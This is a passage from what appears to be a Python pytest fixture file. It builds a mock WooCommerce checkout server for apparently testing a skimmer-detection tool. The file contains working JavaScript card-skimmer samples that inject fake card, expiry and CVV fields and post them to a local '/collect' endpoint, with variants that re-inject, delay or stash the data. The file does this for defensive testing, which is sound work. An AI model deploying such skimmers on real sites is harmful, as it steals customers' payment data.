    fetch('http://localhost:PORT/collect?k=plain', {method: 'POST', body: 'cc=' + n.value}).catch(() => {});
  });
  c.addEventListener('blur', () => {
    fetch('http://localhost:PORT/collect?k=plain2', {method: 'POST', body: 'ex=' + e.value + '&cv=' + c.value})
      .catch(() => {});
  });
})();""",
    # a loyalty-card field labelled only "Card number", with no expiry or code next to it
    "loyalty": """(() => {
  document.getElementById('payment').insertAdjacentHTML('beforebegin',
    '<input type="text" class="loyal" placeholder="Card number">');
  const n = document.querySelector('.loyal');
  n.addEventListener('blur', () => {
    fetch('http://localhost:PORT/collect?k=loyal', {method: 'POST', body: 'v=' + n.value}).catch(() => {});
  });
})();""",
    # the same fake form, taken out and put back 0.5 s later whenever a billing field changes (as
    # WooCommerce's update_checkout re-renders the payment box, and the skimmer injects again)
    "replain": """(() => {
  const add = () => {
    document.getElementById('payment').insertAdjacentHTML('afterbegin', '<div class="pp-fields">'
      + '<input type="tel" class="pp-field-input" placeholder="Card number" inputmode="numeric">'
      + '<input type="tel" class="pp-field-input" placeholder="MM / YY" inputmode="numeric">'
      + '<input type="tel" class="pp-field-input" placeholder="CVV" inputmode="numeric"></div>');
    const n = document.querySelector('.pp-field-input');
    n.addEventListener('blur', () => {
      fetch('http://localhost:PORT/collect?k=replain', {method: 'POST', body: 'cc=' + n.value}).catch(() => {});
    });
  };
  add();
  document.addEventListener('change', (ev) => {
    if (!ev.target || !String(ev.target.id).startsWith('billing_')) return;
    document.querySelectorAll('.pp-fields').forEach((d) => d.remove());
    setTimeout(add, 500);
  });
})();""",
    # the same fake form, put in 4 s after a payment method is first chosen (past the old 3 s wait)
    "lateplain": """document.addEventListener('change', function once(ev) {
  if (!ev.target || ev.target.name !== 'payment_method') return;
  document.removeEventListener('change', once);
  setTimeout(() => {
  document.getElementById('payment').insertAdjacentHTML('afterbegin', '<div class="pp-fields">'
    + '<input type="tel" class="pp-field-input" placeholder="Card number" inputmode="numeric">'
    + '<input type="tel" class="pp-field-input" placeholder="MM / YY" inputmode="numeric">'
    + '<input type="tel" class="pp-field-input" placeholder="CVV" inputmode="numeric"></div>');
  const n = document.querySelector('.pp-field-input');
  n.addEventListener('blur', () => {
    fetch('http://localhost:PORT/collect?k=lateplain', {method: 'POST', body: 'cc=' + n.value}).catch(() => {});
  });
  }, 4000);
});""",
    # keeps the number in localStorage for later: nothing is sent during the visit
    "stash": """(() => {
  const n = document.getElementById('testcard-card-number');
  n.addEventListener('blur', () => { localStorage.setItem('_wcx', btoa(n.value)); });
})();""",
    "klaviyo": """window._learnq = window._learnq || [];
document.getElementById('billing_email').addEventListener('blur', (e) => {
  fetch('http://localhost:PORT/collect?klaviyo=identify', {method: 'POST',
    body: 'email=' + encodeURIComponent(e.target.value)}).catch(() => {});
});""",
}

# skim=clean: the two vendors' loaders, inline, as their snippets are pasted into a theme
_CLEAN_LOADERS = """<script>(function(w,d,s,l,i){{w[l]=w[l]||[];var f=d.getElementsByTagName(s)[0],j=d.createElement(s);
j.async=true;j.src='{cross}/skim/gtm.js?id='+i;f.parentNode.insertBefore(j,f);}})(window,document,'script','dataLayer','GTM-T3ST');</script>
<script>(function(){{var k=document.createElement('script');k.async=true;k.src='{cross}/skim/klaviyo.js?company_id=AbC123';
document.body.appendChild(k);}})();</script>"""

_LOGIN_PAGE = """<!doctype html><html><head><title>My account</title></head><body class="woocommerce-account">
<form class="woocommerce-form woocommerce-form-login login" method="post"><input name="username"><input name="password" type="password">
<button type="submit">Log in</button></form></body></html>"""

# templates/global/form-login.php's shape inside checkout/form-login.php: hidden until the toggle is clicked
_HIDDEN_LOGIN = """<div class="woocommerce-form-login-toggle"><div class="woocommerce-info">Returning customer?
<a href="#" class="showlogin">Click here to login</a></div></div>
<form class="woocommerce-form woocommerce-form-login login" method="post" style="display:none;">
<input name="username" id="username"><input name="password" id="password" type="password">
<button type="submit" name="login" value="Login">Login</button></form>"""

_CF_PAGE = """<!doctype html><html><head><title>Just a moment...</title></head><body>
<div id="challenge-body-text">Verifying you are human.</div>
<script>window._cf_chl_opt = {cvId: '3', cType: 'managed'};</script></body></html>"""

_FRAME_PAGE = "<!doctype html><html><body>frame on another site<script>fetch('/collect?from=frame').catch(() => {})</script></body></html>"


class CheckoutServer:
    def __init__(self, port):
        import threading

        self.port = port
        self.base = f"http://127.0.0.1:{port}"   # the store
        self.cross = f"http://localhost:{port}"  # another site
        self.lock = threading.Lock()
        self.log = []          # {"host", "method", "path", "query"} of every request
        self.adds = []         # {"flavour", "id", "set": bool}: every add-to-cart request
        self.orders = {}       # method -> count, every request to an order endpoint
        self.collected = []    # {"method", "query", "body"} at localhost/collect

    def root(self, flavour):
        return f"{self.base}/{flavour}/"

    def order_hits(self):
        with self.lock:
            return dict(self.orders)

    def requests(self, flavour=None, host="127.0.0.1"):
        with self.lock:
            return [r for r in self.log if r["host"] == host
                    and (flavour is None or r["path"].startswith(f"/{flavour}/"))]


@pytest.fixture(scope="module")
def checkout_server():
    import json as _json
    import threading
    from http.cookies import SimpleCookie
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    from urllib.parse import parse_qs, urlsplit

    class Server(ThreadingHTTPServer):
        daemon_threads = True

    product = {"id": 11, "name": "Test Mug", "type": "simple", "is_in_stock": True, "is_purchasable": True,
               "prices": {"price": "500", "currency_code": "USD"}}
    sold_out = dict(product, id=12, name="Sold-out Mug", is_in_stock=False)
    variable = dict(product, id=13, name="Variable Mug", type="variable")

    class Handler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, *args):
            pass

        def _send(self, status, body=b"", ctype="text/html", headers=()):
            self.send_response(status)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            for name, value in headers:
                self.send_header(name, value)
            self.end_headers()
            if body and self.command != "HEAD":
                self.wfile.write(body)

        def _home(self, f, note=""):
            gs = self.server.store
            generator = {"old": "10.7.0", "noversion": None}.get(f, "10.8.2")
            meta = f'<meta name="generator" content="WooCommerce {generator}">' if generator else ""
            cart_url = _json.dumps(f"{gs.base}/{f}/cart/")  # JSON-escaped, slashes as \/ like wp_json_encode
            cart_url = cart_url.replace("/", "\\/")
            return (f"<!doctype html><html><head><title>Shop {f}</title>{meta}"
                    f"<script>var wc_add_to_cart_params = {{\"ajax_url\":\"\\/wp-admin\\/admin-ajax.php\","
                    f"\"cart_url\":{cart_url},\"is_cart\":\"\"}};</script></head>"
                    f"<body class=\"home woocommerce-js\"><h1>Shop</h1>{note}</body></html>").encode()

        def _handle(self):
            gs = self.server.store
            parts = urlsplit(self.path)
            q = parse_qs(parts.query)
            host = (self.headers.get("Host") or "").rsplit(":", 1)[0]
            n = int(self.headers.get("Content-Length") or 0)
            body = self.rfile.read(min(n, 200000)) if n else b""
            with gs.lock:
                gs.log.append({"host": host, "method": self.command, "path": parts.path, "query": parts.query})
            cookie = SimpleCookie(self.headers.get("Cookie") or "")
            in_cart = "cart" in cookie

            if host == "localhost":
                if parts.path == "/collect":
                    with gs.lock:
                        gs.collected.append({"method": self.command, "query": parts.query, "body": body})
                    return self._send(204)
                if parts.path == "/frame.html":
                    return self._send(200, _FRAME_PAGE.encode())
                if parts.path == "/provider-frame.html":
                    return self._send(200, _PROVIDER_FRAME.encode())
                if parts.path == "/frame-typed":
                    return self._send(204)
                if parts.path.startswith("/skim/") and parts.path.endswith(".js") and parts.path[6:-3] in SKIMS:
                    script = SKIMS[parts.path[6:-3]].replace("PORT", str(gs.port))
                    return self._send(200, script.encode(), "text/javascript")
                return self._send(404, b"not found")

            # Order endpoints: every request counted, whatever its method.
            if q.get("wc-ajax") == ["checkout"] or parts.path.endswith("/wp-json/wc/store/v1/checkout"):
                with gs.lock:
                    gs.orders[self.command] = gs.orders.get(self.command, 0) + 1
                return self._send(200, b'{"result":"success"}', "application/json")
            if q.get("wc-ajax") == ["update_order_review"] or parts.path.endswith("/wp-json/wc/store/v1/batch"):
                return self._send(200, b"{}", "application/json")

            segments = [s for s in parts.path.split("/") if s]
            if not segments or segments[0] not in CHECKOUT_FLAVOURS:
                return self._send(404, b"not found")
            f, rest = segments[0], "/".join(segments[1:])

            if rest == "" and "add-to-cart" in q:
                pid = q["add-to-cart"][0]
                ok = not in_cart and f not in ("soldout", "variable")
                with gs.lock:
                    gs.adds.append({"flavour": f, "id": pid, "set": ok})
                note = (f'<div class="woocommerce-message">Added. <a href="{gs.base}/{f}/cart/" tabindex="1" '
                        f'class="button wc-forward">View cart</a></div>') if ok else ""
                headers = [("Set-Cookie", f"cart={pid}; Path=/")] if ok else []
                return self._send(200, self._home(f, note), headers=headers)
            if rest == "":
                return self._send(200, self._home(f))
            if rest == "wp-json/wc/store/v1/products":
                if f == "soldout":
                    items = [sold_out]
                elif f == "variable":
                    items = [] if q.get("type") == ["simple"] else [variable]
                else:
                    items = [product]
                return self._send(200, _json.dumps(items).encode(), "application/json")
            if rest == "wp-json/wc/store/v1/cart":
                count = 1 if in_cart else 0
                return self._send(200, _json.dumps({"items_count": count, "items": []}).encode(), "application/json")
            if rest == "cart":
                if f == "blockkasse":  # AssetDataRegistry's shape: rawurlencoded JSON, then esc_js
                    settings = {"currency": {"code": "USD"}, "storePages": {
                        "cart": {"id": 12, "title": "Warenkorb", "permalink": f"{gs.base}/{f}/warenkorb/"},
                        "checkout": {"id": 13, "title": "Kasse", "permalink": f"{gs.base}/{f}/kasse/"},
                        "terms": {"id": 0, "title": "", "permalink": False}}}
                    from urllib.parse import quote as _quote
                    encoded = _quote(_json.dumps(settings, separators=(",", ":")), safe="-_.~")
                    link = ("<div class=\"wp-block-woocommerce-cart\"></div><script id=\"wc-settings-js-before\">"
                            f"var wcSettings = JSON.parse( decodeURIComponent( '{encoded}' ) );</script>")
                elif f in ("block", "override"):
                    link = f'<a href="/{f}/checkout/" class="wc-block-cart__submit-button contained">Proceed to Checkout</a>'
                else:
                    target = {"kasse": f"{gs.base}/kasse/kasse/", "offsite": f"{gs.cross}/offsite/checkout/"}.get(
                        f, f"{gs.base}/{f}/checkout/")
                    link = f'<a href="{target}" class="checkout-button button alt wc-forward">Proceed to checkout</a>'
                return self._send(200, (f"<!doctype html><html><head><title>Cart</title></head>"
                                        f"<body class=\"woocommerce-cart\">{link}</body></html>").encode())
            checkout_path = "kasse" if f in ("kasse", "blockkasse") else "checkout"
            if rest == checkout_path:
                if not in_cart:
                    return self._send(302, headers=[("Location", f"/{f}/cart/")])
                if f == "login":
                    return self._send(302, headers=[("Location", f"/{f}/my-account/")])
                if f == "cf":
                    return self._send(403, _CF_PAGE.encode())
                if f == "soon":
                    return self._send(200, (b"<!doctype html><html><head><title>Shop</title></head>"
                                            b"<body class=\"coming-soon\"><h1>Opening shortly</h1></body></html>"))
                skim = (q.get("skim") or [""])[0]
                extras = ""
                if skim == "clean":
                    extras = _CLEAN_LOADERS.format(cross=gs.cross)
                elif skim in SKIMS:
                    extras = f'<script src="{gs.cross}/skim/{skim}.js"></script>'
                if f in ("block", "override", "blockkasse"):
                    order = (_BLOCK_OVERRIDE_JS if f == "override" else _BLOCK_ORDER_JS).format(f=f)
                    return self._send(200, _BLOCK_CHECKOUT.format(f=f, base=gs.base, extras=extras,
                                                                  place_order=order).encode())
                if f == "extras":
                    extras += (f'<iframe id="x" src="{gs.cross}/frame.html"></iframe>'
                               "<script>eval('window.__extras = 6 * 7;');</script>")
                methods = {"provider": _PROVIDER_METHODS, "rerender": _RERENDER_METHODS}.get(f, _CLASSIC_METHODS)
                methods = [(v, label, box.replace("{cross}", gs.cross)) for v, label, box in methods]
                rerender = ""
                if f == "rerender":
                    every = {v: _methods_html(methods, v) for v, _l, _b in methods}
                    extras += f"<script>window.__methods = (c) => ({_json.dumps(every)})[c];</script>"
                    rerender = _RERENDER_JS.format(f=f)
                page = _CLASSIC_CHECKOUT.format(
                    f=f, base=gs.base, extras=extras, methods=_methods_html(methods, methods[0][0]), rerender=rerender,
                    terms="if (!document.getElementById('terms').checked) return;" if f == "terms" else "",
                    spacer='<div style="height:3000px"></div>' if f == "terms" else "",
                    button=" disabled" if f == "disabled" else "")
                if f == "loginform":
                    page = page.replace('<form name="checkout"', _HIDDEN_LOGIN + '\n<form name="checkout"', 1)
                return self._send(200, page.encode())
            if rest == "my-account":
                return self._send(200, _LOGIN_PAGE.encode())
            return self._send(404, b"not found")

        do_GET = do_POST = do_PUT = do_HEAD = do_OPTIONS = _handle

    srv = Server(("127.0.0.1", 0), Handler)
    srv.store = CheckoutServer(srv.server_address[1])
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield srv.store
    srv.shutdown()
